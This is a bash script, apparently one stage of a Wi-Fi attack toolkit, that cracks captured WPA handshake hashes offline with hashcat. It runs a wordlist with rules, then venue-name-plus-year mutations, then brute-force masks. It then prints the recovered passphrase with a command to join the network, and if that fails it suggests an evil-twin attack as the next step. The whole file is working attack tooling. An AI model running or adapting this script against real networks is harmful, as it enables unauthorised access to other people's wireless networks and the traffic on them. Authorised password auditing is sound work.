#!/usr/bin/env bash
# 02b_crack_22000.sh — offline WPA 22000 cracking ladder.
# Usage: ./02b_crack_22000.sh <hash.22000> <wordlist> [venue_token]
# Stage 1 wordlist+rules, stage 2 venue mutations, stage 3 masks. Live status off -q.
set -euo pipefail

HASH=${1:?usage: $0 <hash.22000> <wordlist> [venue_token]}
WORDS=${2:?wordlist required}
TOKEN=${3:-}
OUTDIR=out
POT=out/cracked.pot
mkdir -p "$OUTDIR"
command -v hashcat >/dev/null || { echo "[!] install hashcat"; exit 1; }
[[ -f "$HASH" ]] || { echo "[!] missing $HASH"; exit 1; }

RULES=/usr/share/hashcat/rules
say() { echo -e "\n[*] $*"; }
rm -f out/cracked.txt  # a stale result would short-circuit stages 2 and 3

if [[ -n "$TOKEN" ]]; then
  grep -v -F -x "$TOKEN" "$WORDS" > out/venue-words.txt || true
  python3 - "$TOKEN" >> out/venue-words.txt <<'PY'
import sys
t = sys.argv[1]
years = [str(y) for y in range(2018, 2031)]
for sep in ["", "1", "!", "@", "#", "123", "1234", "!1", "01", "2024!", "2025!"]:
    for y in years:
        print(t + sep + y)
        print(t.lower() + sep + y)
        print(t.capitalize() + sep + y)
for sep in ["1", "123", "!", "!1", "2024", "2025"]:
    print(t + sep)
PY
else
  : > out/venue-words.txt
fi

run() { hashcat -m 22000 --potfile-path "$POT" --quiet "$@" || true; }
show() { hashcat -m 22000 --potfile-path "$POT" --show "$HASH" | tee out/cracked.txt | head || true; }

say "stage 1: dictionary + best64"
run -a 0 -r "$RULES/best64.rule" "$HASH" "$WORDS"
show

if [[ -n "$TOKEN" && ! -s out/cracked.txt ]]; then
  say "stage 2: venue mutations"
  run -a 0 -r "$RULES/dive.rule" "$HASH" out/venue-words.txt
  show
fi

if [[ ! -s out/cracked.txt ]]; then
  say "stage 3: masks (10-digit, 4-digit suffix, venue+4)"
  run -a 3 "$HASH" '?d?d?d?d?d?d?d?d?d?d'
  run -a 3 "$HASH" '?u?l?l?l?l?l?l?d?d?d?d'
  if [[ -n "$TOKEN" ]]; then
    run -a 3 "$HASH" "${TOKEN}?d?d?d?d"
  fi
  show
fi

if [[ -s out/cracked.txt ]]; then
  echo -e "\n[+] CRACKED:"; cat out/cracked.txt
  echo "[+] join: wpa_supplicant -i <man_iface> -c <(wpa_passphrase 'SSID' 'PSK') -D nl80211"
else
  echo -e "\n[!] not cracked; try evil twin (03) or a site-specific list"
fi
